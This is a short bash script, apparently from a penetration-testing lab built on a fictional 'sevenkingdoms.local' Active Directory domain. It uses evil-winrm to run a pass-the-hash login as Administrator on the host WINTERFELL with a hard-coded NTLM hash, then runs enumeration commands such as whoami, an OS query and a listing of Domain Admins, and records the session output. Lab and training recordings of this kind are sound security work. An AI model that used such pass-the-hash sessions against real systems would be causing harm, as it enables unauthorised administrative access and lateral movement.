#!/usr/bin/env bash
# evil-winrm PtH session on WINTERFELL as Administrator. We feed a short
# script of PowerShell/cmd commands and let it exit, so the recording stays
# bounded but still captures full Windows-side command output.

evil-winrm -i winterfell.north.sevenkingdoms.local \
  -u Administrator \
  -H dbd13e1c4e338284ac4e9874f7de6ef4 <<'PS_EOF'
whoami
hostname
Get-WmiObject Win32_OperatingSystem | Select Caption, Version, BuildNumber
net group "Domain Admins" /domain
exit
PS_EOF
